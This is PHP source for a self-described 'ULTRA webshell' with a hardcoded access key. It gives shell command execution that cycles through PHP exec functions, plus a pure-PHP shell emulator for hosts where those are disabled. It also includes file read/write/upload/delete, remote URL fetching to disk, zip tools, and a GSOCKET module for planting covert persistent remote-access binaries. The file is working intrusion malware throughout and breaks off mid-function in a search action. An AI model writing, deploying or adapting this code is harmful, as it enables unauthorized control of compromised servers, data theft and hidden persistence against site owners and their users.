<?php
/* ============================================================================
 * wsh2.php — custom ULTRA webshell
 *   file manager + terminal + bypass everything + DB + tools + GSOCKET planter
 * single file, no deps, PHP 7+ (degrades gracefully on old hosts)
 * auth: ?k=KEY  (cookie after first hit)   change $KEY below
 * ==========================================================================*/
error_reporting(E_ALL & ~E_DEPRECATED & ~E_NOTICE & ~E_WARNING);
@ini_set('display_errors','0');
set_time_limit(is_callable('set_time_limit')?300:0);
$KEY = 'zxkys6677';                                 /* <<< password global */
$SELF = __FILE__;
$BASE = rtrim(dirname(__FILE__),'/\\');
$GS_DIR = $BASE.'/.gsocket';
$GS_SECRET_FILE = $BASE.'/.gs_secret';
$GS_LOG = '/tmp/wsh_gsocket.log';
$GS_PIDF = $BASE.'/.gs_pid';

/* ---------------------------------------------------------------- utils */
function h($s){ return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }
function jerr($m){ header('Content-Type: application/json; charset=utf-8'); echo json_encode(array('ok'=>false,'msg'=>$m)); exit; }
function jok($arr){ header('Content-Type: application/json; charset=utf-8'); echo json_encode($arr+array('ok'=>true)); exit; }
function rnum($v,$d=0){ return (is_numeric($v))? (float)$v : $d; }
function fmt_size($n){
  $u=array('B','K','M','G','T'); $i=0; $n=(float)$n;
  while($n>=1024 && $i<count($u)-1){ $n/=1024; $i++; }
  return round($n,$i?1:0).' '.$u[$i];
}
function own($f){
  if(function_exists('posix_getpwuid') && function_exists('fileowner')){
    $p=@posix_getpwuid(@fileowner($f)); if($p) return $p['name'];
  }
  return '?';
}
function mode_str($f){
  if(!function_exists('fileperms')) return '?';
  $m=@fileperms($f); if(!$m) return '?';
  $t='rwxrwxrwx';
  for($i=0;$i<9;$i++){ $t[$i] = (($m & (1<<(8-$i)))) ? $t[$i] : '-'; }
  return sprintf('%o ', $m & 0777).substr(sprintf('%o',$m & 0777),-3).' '.
         (($m & 0x4000)?'d':(($m & 0xA000)?'l':'-')).' '.$t;
}
function is_url($s){ return preg_match('#^https?://#i',$s); }
function rrmdir($d){
  if(!is_dir($d)){ @unlink($d); return true; }
  foreach(scandir($d) as $f){ if($f==='.'||$f==='..') continue;
    $q=$d.'/'.$f; is_dir($q)&&!is_link($q) ? rrmdir($q) : @unlink($q); }
  return @rmdir($d);
}
function rel($p){ global $BASE; $p=str_replace('\\','/',$p); $b=$BASE.'/';
  return (strpos($p,$b)===0) ? substr($p,strlen($b)) : $p; }

/* resolve to absolute, honoring the shell's current virtual dir ($W_CWD set by cd) */
function abspath($p){
  global $BASE,$W_CWD;
  $p=trim((string)$p);
  if($p==='') return $W_CWD ?: $BASE;
  if(preg_match('#^~(/.*)?$#',$p)){ $h=getenv('HOME')?:'/root'; return ($h.rtrim(substr($p,1))); }
  if($p[0]!=='/' && !preg_match('#^[A-Za-z]:[\\\\/]#',$p)){
    $base=($W_CWD ?: $BASE);
    $p=rtrim($base,'/').'/'.ltrim($p,'/');
  }
  $out=array(); foreach(explode('/',$p) as $seg){ if($seg===''||$seg==='.')continue;
    if($seg==='..'){ array_pop($out); continue; } $out[]=$seg; }
  return '/'.implode('/',$out);
}

$W_CWD=null;
$SELF=@realpath(__FILE__)?:__FILE__;
$W_ENGINE=W_any_engine();          /* cached preference */
function W_engines(){
  $fs=array('proc_open','exec','shell_exec','system','passthru','popen');
  $e=array();
  foreach($fs as $f){ $e[$f]=function_exists($f); }
  $dis=@ini_get('disable_functions');
  $e['disabled']=array_values(array_filter(array_map('trim',explode(',',$dis))));
  return $e;
}
function W_any_engine(){ foreach(W_engines() as $k=>$v) if($v&&$k!=='disabled') return $k; return null; }
function W_run($cmd,$cwd=null,$timeout=60){
  global $W_ENGINE;
  $cmd=(string)$cmd;
  $full=null;
  if($cwd && is_dir($cwd)) $full='cd '.escapeshellarg($cwd).' 2>/dev/null; { '.$cmd.'; } 2>&1';
  else $full=$cmd.' 2>&1';
  /* 1 proc_open */
  if(function_exists('proc_open')){
    $desc=array(1=>array('pipe','w'),2=>array('pipe','w'));
    $proc=@proc_open($full,$desc,$pipes,$cwd?:null);
    if(is_resource($proc)){
      $out=''; $t0=microtime(true); $done=false;
      stream_set_blocking($pipes[1],0); stream_set_blocking($pipes[2],0);
      while(!feof($pipes[1]) || !feof($pipes[2])){
        $rd=array($pipes[1],$pipes[2]); $wl=null;
        $except=null;
        $ready=stream_select($rd,$wl,$except,0,250000);
        if($ready===false) break;
        foreach($rd as $s){ $chunk=fread($s,8192); if($chunk!==false&&$chunk!=='') $out.=$chunk; }
        if(microtime(true)-$t0>$timeout){
          $st=@proc_get_status($proc);
          if($st && $st['running']){ @proc_terminate($proc); $out.="\n[timeout {$timeout}s — killed]\n"; }
          break;
        }
      }
      fclose($pipes[1]); fclose($pipes[2]);
      $rc=@proc_close($proc);
      $W_ENGINE='proc_open';
      return array('out'=>$out,'rc'=>$rc,'eng'=>'proc_open');
    }
  }
  /* 2 exec */
  if(function_exists('exec')){
    $lines=array(); $rc=0;
    @exec($full,$lines,$rc);
    $W_ENGINE='exec';
    return array('out'=>implode("\n",$lines),'rc'=>$rc,'eng'=>'exec');
  }
  /* 3 shell_exec */
  if(function_exists('shell_exec')){
    $o=@shell_exec($full);
    $W_ENGINE='shell_exec';
    return array('out'=>(string)$o,'rc'=>0,'eng'=>'shell_exec');
  }
  /* 4 system (ob) */
  if(function_exists('system')){
    ob_start(); @system($full,$rc); $o=ob_get_clean();
    $W_ENGINE='system';
    return array('out'=>$o,'rc'=>$rc,'eng'=>'system');
  }
  /* 5 passthru (ob) */
  if(function_exists('passthru')){
    ob_start(); @passthru($full,$rc); $o=ob_get_clean();
    $W_ENGINE='passthru';
    return array('out'=>$o,'rc'=>$rc,'eng'=>'passthru');
  }
  /* 6 popen */
  if(function_exists('popen')){
    $fh=@popen($full,'r');
    if($fh){ $o=''; while(!feof($fh)) $o.=fread($fh,8192); @pclose($fh);
      $W_ENGINE='popen';
      return array('out'=>$o,'rc'=>0,'eng'=>'popen'); }
  }
  return array('out'=>null,'rc'=>null,'eng'=>null);
}
/* pure-PHP shell emulation when EVERYTHING is disabled */
function W_emul($cmd,$cwd){
  global $W_CWD; if($W_CWD) $cwd=$W_CWD;
  $segs=preg_split('/\s*(?:;|&&|\|\|)\s*/',trim((string)$cmd),-1,PREG_SPLIT_NO_EMPTY);
  if(count($segs)>1){ $o=''; foreach($segs as $sg)$o.=W_emul($sg,$cwd); return $o; }
  $tok=preg_split('/\s+/',$cmd,-1,PREG_SPLIT_NO_EMPTY);
  if(!$tok) return '';
  $c=array_shift($tok);
  /* glob expansion token-provider (pfx/usr/bin/*, data.tar.* dll) */
  $hasg=false; foreach($tok as $t){ if(strpos($t,'*')!==false||strpos($t,'?')!==false){ $hasg=true; break; } }
  if($hasg){ $gx=array();
    foreach($tok as $t){
      if(strpos($t,'*')!==false||strpos($t,'?')!==false){
        $m=@glob(($t[0]==='/')?$t:rtrim($cwd,'/').'/'.$t);
        if($m && count($m)){ foreach($m as $mm)$gx[]=$mm; continue; }
      }
      $gx[]=$t;
    }
    $tok=$gx;
  }
  $need=function($n,$m=null) use ($cwd){ /* noop guard */ };
  switch(strtolower($c)){
    case 'pwd': return $cwd."\n";
    case 'cd':
      $t=isset($tok[0])?$tok[0]:'~';
      $np=($t[0]==='/')?$t:rtrim($cwd,'/').'/'.$t;
      $np=preg_replace('#/\./#','/',$np);
      if(is_dir($np)){ $W_CWD=$np; return "cwd => $np\n"; }
      return "cd: $t: No such directory\n";
    case 'ls':
      $flags=''; $dirs=array();
      foreach($tok as $t){ if($t[0]==='-'){ $flags.=$t; } else $dirs[]=$t; }
      if(!$dirs) $dirs=array('.');
      $long=(strpos($flags,'l')!==false);
      $all=(strpos($flags,'a')!==false);
      $out='';
      foreach($dirs as $d){
        $dp=($d[0]==='/')?$d:rtrim($cwd,'/').'/'.$d;
        if(!is_dir($dp)){ $out.=$d.(is_file($dp)?'':' (not found)')."\n"; continue; }
        $out.=(count($dirs)>1)?$dp.':\n':'';
        $fs=scandir($dp); sort($fs);
        $rows=array();
        foreach($fs as $f){
          if(!$all && $f[0]==='.') continue;
          $q=$dp.'/'.$f;
          if($long){
            $sz=is_dir($q)?'-':@filesize($q);
            $mt=@filemtime($q);
            $rows[]=sprintf('%-10s %10s %12s %s',$f,fmt_size($sz),$mt?date('M j H:i',$mt):'-',own($q));
          } else $rows[]=$f.(is_dir($q)?'/':'');
        }
        $out.=implode("\n",$rows)."\n";
      }
      return $out;
    case 'cat': case 'head': case 'tail':
      $n=20; $files=array();
      for($i=0;$i<count($tok);$i++){
        if($tok[$i]==='-n'&&isset($tok[$i+1])){ $n=(int)$tok[$i+1]; $i++; }
        elseif($tok[$i][0]==='-'){}
        else $files[]=$tok[$i];
      }
      if(!$files) return "usage: $c [-n N] FILE\n";
      $out='';
      foreach($files as $fp){
        $p=($fp[0]==='/')?$fp:rtrim($cwd,'/').'/'.$fp;
        if(!is_file($p)){ $out.="$c: $fp: not found\n"; continue; }
        $data=@file($p,FILE_IGNORE_NEW_LINES);
        if($data===false){ $out.="$c: $fp: unreadable\n"; continue; }
        if($c==='head') $data=array_slice($data,0,$n);
        elseif($c==='tail') $data=array_slice($data,-$n);
$out.=(count($files)>1?"==> $fp <==\n":'').implode("\n",$data)."\n";
      }
      return $out;
    case 'grep':
      $re=null; $files=array(); $ic=false;
      for($i=0;$i<count($tok);$i++){
        $t=$tok[$i];
        if($t==='-i'||$t==='--invert-match'){}
        elseif($t[0]==='-'){}
        elseif($re===null) $re=$t;
        else $files[]=$t;
      }
      if(!$re) return "usage: grep PAT FILE...\n";
      if(!$files) return "usage: grep PAT FILE...\n";
      $out='';
      foreach($files as $fp){
        $p=($fp[0]==='/')?$fp:rtrim($cwd,'/').'/'.$fp;
        if(!is_file($p)) continue;
        $ln=0;
        foreach(@file($p) as $line){ $ln++;
          if(preg_match('#'.$re.'#i',$line)) $out.="$fp:$ln:".trim($line)."\n";
        }
      }
      return $out===''?"(no match)\n":$out;
    case 'df':
      $tot=@disk_total_space('/'); $fr=@disk_free_space('/');
      if($tot===false) return "df: n/a\n";
      return "Filesystem Size Used Avail Use%\n/ ".fmt_size($tot).' '.fmt_size($tot-$fr).' '.fmt_size($fr).' '.round(100*($tot-$fr)/max(1,$tot))."%\n";
    case 'free':
      if(is_readable('/proc/meminfo')){
        $mi=array(); foreach(@file('/proc/meminfo') as $l){ $p=preg_split('/:\s+/',$l,2); $mi[$p[0]]=$p[1]; }
        return 'MemTotal: '.@$mi['MemTotal']."\nMemFree: ".@$mi['MemFree']."\nMemAvailable: ".@$mi['MemAvailable']."\n";
      }
      return 'memory_get_usage: '.fmt_size(memory_get_usage())."\n";
    case 'id': case 'whoami':
      if(function_exists('posix_geteuid')){
        $u=@posix_getpwuid(posix_geteuid());
        return 'uid='.posix_geteuid().' '.($u?$u['name']:'?');
      }
      return function_exists('get_current_user') ? get_current_user() : '?';
    case 'uname':
      return (function_exists('php_uname')?php_uname('a'):'?')." php=".PHP_VERSION." sapi=".PHP_SAPI."\n";
    case 'env': case 'printenv':
      $out='';
      foreach($_SERVER as $k=>$v){ if(is_string($v)||is_numeric($v)) $out.=$k.'='.$v."\n"; }
      return $out;
    case 'mkdir': case 'rmdir':
      $t=isset($tok[0])?$tok[0]:''; $p=($t[0]==='/')?$t:rtrim($cwd,'/').'/'.$t;
      if($c==='mkdir'){ return (@mkdir($p,0777,true)||is_dir($p))?"\n":"mkdir: $t failed\n"; }
      return (@rmdir($p))?"\n":"rmdir: $t failed\n";
    case 'rm':
      $out='';
      foreach($tok as $t){ if($t[0]==='-') continue;
        $p=($t[0]==='/')?$t:rtrim($cwd,'/').'/'.$t;
        @unlink($p)?:$out.="rm: $t: nope\n";
      }
      return $out;
    case 'touch':
      $t=isset($tok[0])?$tok[0]:''; $p=($t[0]==='/')?$t:rtrim($cwd,'/').'/'.$t;
      if(!file_exists($p)) @file_put_contents($p,'');
      @touch($p); return "\n";
    case 'chmod':
      $m=isset($tok[0])?(int)octdec($tok[0]):0644; $t=isset($tok[1])?$tok[0]:'';
      $p=($t[0]==='/')?$t:rtrim($cwd,'/').'/'.$t;
      return @chmod($p,$m)?"\n":"chmod: $t failed\n";
    case 'wget': case 'curl':
      $url=null; $dest=null;
      foreach($tok as $t){ if(is_url($t)) $url=$t; elseif($dest===null&&$t[0]!=='-') $dest=$t; }
      if(!$url) return "usage: $c URL [DEST]\n";
      $data=@file_get_contents($url);
      if($data===false) return "$c: fetch failed $url\n";
      if(!$dest){ $dest=basename(parse_url($url,PHP_URL_PATH)) ?: 'fetch.bin'; }
      $dp=($dest[0]==='/')?$dest:rtrim($cwd,'/').'/'.$dest;
      @file_put_contents($dp,$data);
      return "saved $dp (".fmt_size(strlen($data)).")\n";
    case 'ar': { /* ar x FILE.deb — ekstrak member ar (buat deb-extract rootless) */
      $f=null; foreach($tok as $t){ if($t!=='x'&&$t!=='t'&&$t!==''&&$t[0]!=='-'){$f=$t;break;} }
      if(!$f) return "usage: ar x FILE\n";
      $fp=($f[0]==='/')?$f:rtrim($cwd,'/').'/'.$f;
      $d=@file_get_contents($fp); if($d===false||strlen($d)<60) return "ar: $f: gketemu/kosong\n";
      if(substr($d,0,8)!=="!<arch>\n") return "ar: $f: bukan ar archive\n";
      $body=substr($d,8); $n=0; $names='';
      while(strlen($body)>=60){
        $hdr=substr($body,0,60); $body=substr($body,60);
        $nm=rtrim(substr($hdr,0,16)); $sz=(int)trim(substr($hdr,48,10));
        $clean=preg_replace('/[^A-Za-z0-9._+-]/','',$nm);
        if($clean===''||$sz<0||$sz>50000000) break;
        $data=substr($body,0,$sz); $body=substr($body,$sz+($sz%2));
        if(strpos($nm,'/')!==false || $nm==='/' ) continue;      /* longname/symtab skip */
        @file_put_contents(rtrim($cwd,'/').'/'.$clean,$data); $n++; $names.=$clean.' ';
      }
      return $n?("ar: ekstrak $n member ke $cwd: $names\n"):"ar: 0 member\n";
    }
    case 'tar': { /* tar -xf/-xzf ARCHIVE [-C DIR] — minimal USTAR reader (gzip only) */
      $comp=''; $arch=null; $cdot=null;
      for($i=0;$i<count($tok);$i++){ $t=$tok[$i];
        if($t==='-C'||$t==='--directory'){ $cdot=$i+1<count($tok)?$tok[$i+1]:null; continue; }
        if(preg_match('/^-/',$t)){ $fl=ltrim($t,'-');
          if(strpos($fl,'z')!==false)$comp='gz'; elseif(strpos($fl,'Z')!==false)$comp='Z'; continue; }
        if($arch===null){ $arch=$t; }
      }
      if(!$arch) return "usage: tar -xzf ARCHIVE [-C DIR]\n";
      $ap=($arch[0]==='/')?$arch:rtrim($cwd,'/').'/'.$arch;
      $d=@file_get_contents($ap); if($d===false) return "tar: $arch: not found\n";
      if($comp==='gz'){ $g=@gzdecode($d); if($g!==false&&$g!=='') $d=$g; }
      $dir=($cdot!==null)?(($cdot[0]==='/')?$cdot:rtrim($cwd,'/').'/'.$cdot):$cwd;
      $cnt=0; $p=0; $len=strlen($d);
      while($p+512<=$len){
        $hdr=substr($d,$p,512); $p+=512;
        $nm=rtrim(substr($hdr,0,100),"\0 "); if($nm==='')break;
        $nm=preg_replace('#^\./#','',$nm);
        $sz=octdec(trim(substr($hdr,124,12))); $ty=isset($hdr[156])?$hdr[156]:'0';
        $data=substr($d,$p,$sz); $p+=(int)(ceil($sz/512)*512);
        if($nm===''||strpos($nm,"\0")!==false) continue;
        $full=rtrim($dir,'/').'/'.ltrim($nm,'/');
        if($ty==='5'||substr($nm,-1)==='/'){ @mkdir($full,0777,true); continue; }
        if($ty==='1'||$ty==='2') continue;                        /* link: skip */
        if(@file_put_contents($full,$data)!==false) $cnt++;
      }
      return $cnt?("tar: $cnt entry -> $dir\n"):("tar: 0 entry (mungkin xz/bzip2? coba jalur static)\n");
    }
    case 'clear': case 'history': return '';
    default:
      return "[emul] '$c' gak dikenal — semua exec func disable.\n".
             "builtin: pwd cd ls cat head tail grep df free id uname env mkdir rmdir rm touch chmod wget curl\n";
  }
}
function W_term($cmd,$cwd=null){
  global $BASE;
  $cwd=$cwd && is_dir($cwd)?$cwd:$BASE;
  $r=W_run($cmd,$cwd,90);
  if($r['out']!==null) return $r;
  $eng=W_any_engine();
  if($eng===null){
    return array('out'=>W_emul($cmd,$cwd),'rc'=>0,'eng'=>'emulated');
  }
  return $r;
}

/* run-or-emulate: dipakai action yang butuh exec beneran tapi bisa jadi host tanpa satu pun engine */
function W_rx($cmd,$to=120){
  global $BASE;
  $r=W_run($cmd,null,$to);
  if($r['out']===null) $r=array('out'=>W_emul($cmd,$BASE),'rc'=>0,'eng'=>'emulated');
  return $r;
}

/* --------------------------------------------------------------- gsocket */
function gs_okbin($c){
  if(!$c||!is_file($c)||!is_executable($c)) return false;
  $mg=@file_get_contents($c,false,null,0,4);
  if($mg===false||strlen($mg)<2) return false;
  return $mg==="\x7fELF" || strpos($mg,'#!')===0;
}
function gs_bin(){
  global $GS_DIR;
  /* gsocket wrapper ATAU gs-netcat/blitz langsung — dua-duanya valid */
  $bases=array('/usr/bin','/usr/local/bin','/opt/bin',(getenv('HOME')?:'').'/.local/bin',
               $GS_DIR.'/bin',$GS_DIR,$GS_DIR.'/pfx/usr/bin','/usr/games');
  $names=array('gsocket','gs-netcat','blitz');
  $cands=array();
  foreach($bases as $b){ if($b==='')continue; foreach($names as $n) $cands[]=$b.'/'.$n; }
  foreach($cands as $c){ if(gs_okbin($c)) return $c; }
  $pf=@file_get_contents($GS_DIR.'/paths.txt');
  if($pf){ foreach(preg_split('/\R/',$pf) as $c){ $c=trim($c);
    if(gs_okbin($c)) return $c; } }
  return null;
}
function gs_add_path($p){
  global $GS_DIR;
  @mkdir($GS_DIR,0777,true);
  $cur=@file_get_contents($GS_DIR.'/paths.txt'); $lines=$cur?preg_split('/\R/',$cur):array();
  if(!in_array($p,$lines,true)){ $lines[]=$p; @file_put_contents($GS_DIR.'/paths.txt',implode("\n",$lines)); }
}
function gs_secret(){
  global $GS_SECRET_FILE;
  $s=@file_get_contents($GS_SECRET_FILE);
  $s=trim((string)$s);
  if($s!=='' ) return $s;
  return null;
}
function gs_makesecret(){
  global $GS_SECRET_FILE;
  $s=null;
  $b=gs_bin();
  if($b){
    $r=W_run(escapeshellarg($b).' -g',null,20);
    if($r['out']){
      foreach(preg_split('/\R/',$r['out']) as $ln){
        $ln=trim($ln);
        if($ln!=='' && preg_match('/^[A-Za-z0-9_.\-]{6,64}$/',$ln)) $s=$ln;
      }
    }
  }
  if(!$s){
    $raw='';
    if(is_readable('/dev/urandom')) $raw=@file_get_contents('/dev/urandom',false,null,0,24);
    if(strlen($raw)<24) $raw=random_bytes_compat(24);
    $b32=rtrim(base_convert(bin2hex(substr($raw,0,16)),16,32),'=');
    $s=strtoupper(substr($b32,0,16));
    if(strlen($s)<8) $s='GS'.strtoupper(bin2hex(substr($raw,0,8)));
  }
  $alt=@file_put_contents($GS_SECRET_FILE,$s."\n");
  return $s;
}
function random_bytes_compat($n){
  if(function_exists('random_bytes')){ try{ return random_bytes($n);}catch(Exception$e){} }
  if(function_exists('openssl_random_pseudo_bytes')){ $b=openssl_random_pseudo_bytes($n); if($b!==false) return $b; }
  $o=''; for($i=0;$i<$n;$i++) $o.=chr(mt_rand(0,255)); return $o;
}
function gs_procs(){
  global $GS_SECRET_FILE;
  $sec=@file_get_contents($GS_SECRET_FILE); $sec=trim((string)$sec);
  $out=array();
  if(!is_dir('/proc')) return $out;
  foreach((array)@scandir('/proc') as $d){
    if(!ctype_digit($d)) continue;
    $cl=@file_get_contents("/proc/$d/cmdline");
    if($cl===false||$cl==='') continue;
    $cl=rtrim(str_replace("\0",' ',$cl));
    if(stripos($cl,'gsocket')!==false
       || stripos($cl,'gs-netcat')!==false || stripos($cl,'gs-sftp')!==false
       || stripos($cl,'gs-mount')!==false || stripos($cl,'blitz')!==false
       || ($sec!=='' && strpos($cl,$sec)!==false)
       || preg_match('/(^|\s)(nc|netcat)\s.*-lp?\s*\d+/',$cl)
       || stripos($cl,'socat ')===0){
      $out[]=array('pid'=>$d,'cmd'=>$cl);
    }
  }
  return $out;
}
function gs_version($bin){
  $r=W_run('dpkg-query -W -f=\'${Version}\' gsocket 2>/dev/null',null,10);
  if($r['out'] && preg_match('/^\d+\.\d+/',$r['out'])) return trim($r['out']);
  $r=W_run(escapeshellarg($bin).' --version 2>&1',null,10);
  if($r['out']){
    foreach(preg_split('/\R/',$r['out']) as $ln){
      $ln=trim($ln);
      if($ln===''||stripos($ln,'error')!==false||stripos($ln,'not found')!==false) continue;
      return $ln;
    }
  }
  $r=W_run('dpkg-query -W gsocket 2>/dev/null',null,10);
  if($r['out']) return trim(preg_split('/\R/',$r['out'])[0]);
  return is_file($bin)?('bin '.fmt_size(@filesize($bin))):'?';
}

/* ----------------------------------------------------------------- auth */
$kreq=$_REQUEST['k'] ?? '';
$kcok=$_COOKIE['wsh_k'] ?? '';
$auth=hash_equals($KEY,(string)$kreq) || hash_equals($KEY,(string)$kcok);
if(!$auth && isset($_REQUEST['k'])){ @setcookie('wsh_k',$KEY,time()+86400*30,'/','','',true); }
$act=$_REQUEST['a'] ?? '';

/* ============================================================== ACTIONS */
if($act){
  if(!$auth) jerr('bad key');
  switch($act){

  case 'ping': jok(array('user'=>function_exists('posix_get_current_user')?'?':get_current_user(),
                          'host'=>gethostname(),'php'=>PHP_VERSION,'engine'=>W_any_engine()));

  case 'engines':
    $e=W_engines();
    jok(array('engines'=>$e,'used'=>W_any_engine(),'mem'=>fmt_size(memory_get_usage(true)),
              'maxup'=>fmt_size(rnum(ini_get('upload_max_filesize'),0)),
              'post'=>fmt_size(rnum(ini_get('post_max_size'),0)),
              'ow'=>ini_get('open_basedir')?:'(none)',
              'suhos'=>ini_get('suhos')));

  case 'sysinfo':
    $inf=array();
    if(function_exists('posix_getuid')){
      $u=@posix_getpwuid(posix_getuid()); $inf['uid']=posix_getuid().' ('.($u?$u['name']:'?').')';
    } else $inf['uid']='?';
    $inf['os']=function_exists('php_uname')?php_uname():'?';
    $inf['server']=$_SERVER['SERVER_SOFTWARE'] ?? $_SERVER['SERVER_NAME'] ?? '?';
    $inf['docroot']=$BASE;
    $inf['php_sapi']=PHP_SAPI;
    $inf['memlimit']=ini_get('memory_limit');
    $tot=@disk_total_space($BASE); $fr=@disk_free_space($BASE);
    if($tot){ $inf['disk']=fmt_size($tot).' total / '.fmt_size($fr).' free'; }
    $inf['writable_base']=is_writable($BASE)?'yes':'no';
    $inf['wp']=is_file(dirname($BASE).'/wp-load.php')||(is_file($BASE.'/../../wp-load.php'))?'yes(?)':'?';
    jok($inf);

  case 'ls': {
    $p=abspath($_REQUEST['p'] ?? '');
    if(!is_dir($p)) jerr('bukan folder: '.rel($p));
    $items=array();
    foreach((array)scandir($p) as $f){
      if($f==='.'||$f==='..') continue;
      $q=$p.'/'.$f;
      $items[]=array('n'=>$f,'d'=>is_dir($q),'l'=>is_link($q),
                     's'=>is_dir($q)?'-':@filesize($q),
                     'm'=>@filemtime($q),'mo'=>mode_str($q),'o'=>own($q),
                     'w'=>is_writable($q));
    }
    usort($items,function($a,$b){ return ($a['d']!==$b['d'])?($a['d']?-1:1):strcmp($a['n'],$b['n']); });
    jok(array('p'=>$p,'rel'=>rel($p),'parent'=>dirname($p),'items'=>$items,'w'=>is_writable($p)));
  }

  case 'tree': {
    $p=abspath($_REQUEST['p'] ?? '');
    $out=array();
    if(is_dir($p)){
      foreach((array)scandir($p) as $f){ if($f[0]==='.') continue;
        if(is_dir($p.'/'.$f)) $out[]=array('n'=>$f,'p'=>$p.'/'.$f); }
    }
    jok(array('dirs'=>$out));
  }

  case 'read': {
    $p=abspath($_REQUEST['p'] ?? '');
    if(!is_file($p)) jerr('bukan file');
    $sz=@filesize($p);
    $meta=array('p'=>$p,'size'=>$sz,'size_h'=>fmt_size($sz),'mode'=>mode_str($p),'own'=>own($p),
                'mtime'=>date('Y-m-d H:i:s',@filemtime($p)),'w'=>is_writable($p),
                'ext'=>strtolower(pathinfo($p,PATHINFO_EXTENSION)));
    $lim=512*1024;
    if($sz>$lim){ jok($meta+array('big'=>true,'preview'=>substr(@file_get_contents($p,false,null,0,2000)))); break; }
    $data=@file_get_contents($p);
    $bin=preg_match('/[\x00-\x08\x0B\x0C\x0E-\x1F]/',$data);
    if($bin && !in_array($meta['ext'],array('php','txt','md','json','xml','html','css','js','sh','csv','log','ini','yml','yaml')))
      jok($meta+array('bin'=>true));
    jok($meta+array('data'=>(string)$data));
  }

  case 'save': {
    $p=abspath($_REQUEST['p'] ?? '');
    $d=$_REQUEST['data'] ?? '';
    if(file_put_contents($p,$d)===false) jerr('gagal nulis (perm?)');
    jok(array('p'=>$p,'size'=>filesize($p)));
  }

  /* --- bypass upload: raw body, chunked append, base64 ------------------ */
  case 'write': {
    $p=abspath($_REQUEST['p'] ?? '');
    $b64=$_REQUEST['b64'] ?? '';
    $raw=base64_decode($b64,true);
    if($raw===false) $raw=$b64;                       /* izinin raw juga */
    $mode=$_REQUEST['mode'] ?? 'put';
    if($mode==='append'){
      if(file_put_contents($p,$raw,FILE_APPEND)===false) jerr('append gagal');
    } else {
      if(file_put_contents($p,$raw)===false) jerr('write gagal');
    }
    jok(array('p'=>$p,'size'=>filesize($p),'mode'=>$mode));
  }

  case 'upload': {
    $p=abspath($_REQUEST['p'] ?? '');
    if(!is_dir($p)) @mkdir($p,0777,true);
    $res=array();
    $F=$_FILES;
    if(isset($F['f']) && is_array($F['f']['name'])){
      foreach($F['f']['name'] as $i=>$n){
        if($n==='') continue;
        $dst=rtrim($p,'/').'/'.basename($n);
        $mv=@move_uploaded_file($F['f']['tmp_name'][$i],$dst);
        if(!$mv){ $mv=@copy($F['f']['tmp_name'][$i],$dst); }
        $res[]=array('n'=>$n,'to'=>$dst,'ok'=>(bool)$mv,'size'=>@filesize($dst));
      }
    } elseif(isset($F['f']['name'])){
      $dst=rtrim($p,'/').'/'.basename($F['f']['name']);
      $mv=@move_uploaded_file($F['f']['tmp_name'],$dst);
      if(!$mv) $mv=@copy($F['f']['tmp_name'],$dst);
      $res[]=array('n'=>$F['f']['name'],'to'=>$dst,'ok'=>(bool)$mv,'size'=>@filesize($dst));
    } else jerr('gak ada file');
    jok(array('res'=>$res));
  }

  case 'fetch': {
    $url=trim($_REQUEST['url'] ?? ''); $p=abspath($_REQUEST['p'] ?? '');
    if(!is_url($url)) jerr('url ga jelas');
    $data=@file_get_contents($url);
    if($data===false && function_exists('curl_init')){
      $ch=curl_init($url); curl_setopt_array($ch,array(CURLOPT_RETURNTRANSFER=>1,CURLOPT_FOLLOWLOCATION=>1,CURLOPT_TIMEOUT=>60));
      $data=curl_exec($ch); curl_close($ch);
    }
    if($data===false) jerr('fetch gagal: '.$url);
    if(file_put_contents($p,$data)===false) jerr('nulis gagal');
    jok(array('p'=>$p,'size'=>filesize($p),'url'=>$url));
  }

  case 'mkdir': { $p=abspath($_REQUEST['p'] ?? '');
    if(@mkdir($p,0777,true)||is_dir($p)) jok(array('p'=>$p)); jerr('mkdir gagal'); }

  case 'mkfile': { $p=abspath($_REQUEST['p'] ?? '');
    if(file_exists($p)) jerr('udah ada');
    if(file_put_contents($p,($_REQUEST['data'] ?? ''))===false) jerr('mkfile gagal');
    jok(array('p'=>$p)); }

  case 'rename': { $from=abspath($_REQUEST['from'] ?? ''); $to=abspath($_REQUEST['to'] ?? '');
    if(!file_exists($from)) jerr('ga ada');
    if(@rename($from,$to)) jok(array('to'=>$to)); jerr('rename gagal'); }

  case 'del': { $p=abspath($_REQUEST['p'] ?? ''); $rec=(($_REQUEST['rec'] ?? '')==='1');
    if(!file_exists($p)&&!is_link($p)) jerr('ga ada');
    if(is_dir($p)&&!is_link($p)){
      if(!$rec) jerr('folder — kirim rec=1');
      if(!rrmdir($p)) jerr('rrmdir gagal (perm?)');
    } else { if(!@unlink($p)) jerr('unlink gagal'); }
    jok(array('deleted'=>true,'p'=>$p)); }

  case 'chmod': { $p=abspath($_REQUEST['p'] ?? ''); $m=octdec(trim($_REQUEST['m'] ?? '644'));
    if(@chmod($p,$m)) jok(array('p'=>$p,'mode'=>mode_str($p))); jerr('chmod gagal'); }

  case 'zip': {
    if(!class_exists('ZipArchive')) jerr('ZipArchive mati');
    $src=abspath($_REQUEST['p'] ?? ''); $z=abspath($_REQUEST['z'] ?? '');
    if(!$z) $z=rtrim($src,'/').'_'.date('YmdHis').'.zip';
    $zip=new ZipArchive(); $zip->open($z,ZipArchive::CREATE|ZipArchive::OVERWRITE);
    $cnt=0;
    $add=function($dir) use ($zip,&$add,&$cnt,$src){
      foreach((array)scandir($dir) as $f){ if($f[0]==='.') continue;
        $q=$dir.'/'.$f;
        if(is_dir($q)){ $zip->addEmptyDir(substr($q,strlen(rtrim($src,'/')))+1); $add($q); }
        else { $zip->addFile($q,substr($q,strlen(rtrim($src,'/')))+1); $cnt++; } }
    };
    if(is_file($src)){ $zip->addFile($src,basename($src)); $cnt=1; }
    elseif(is_dir($src)) $add($src);
    $zip->close();
    jok(array('z'=>$z,'files'=>$cnt,'size'=>@filesize($z)));
  }

  case 'unzip': {
    if(!class_exists('ZipArchive')) jerr('ZipArchive mati');
    $z=abspath($_REQUEST['z'] ?? ''); $to=abspath($_REQUEST['to'] ?? '');
    if(!is_file($z)) jerr('zip ga ada');
    if(!is_dir($to)) @mkdir($to,0777,true);
    $zip=new ZipArchive(); if($zip->open($z)!==true) jerr('zip rusak');
    $zip->extractTo($to); $zip->close();
    jok(array('to'=>$to));
  }

  case 'search': {
    $p=abspath($_REQUEST['p'] ?? ''); $re=$_REQUEST['re'] ?? '';
    if($re===''||!is_dir($p)) jerr('perlu folder+pola');
    $hits=array(); $n=0;
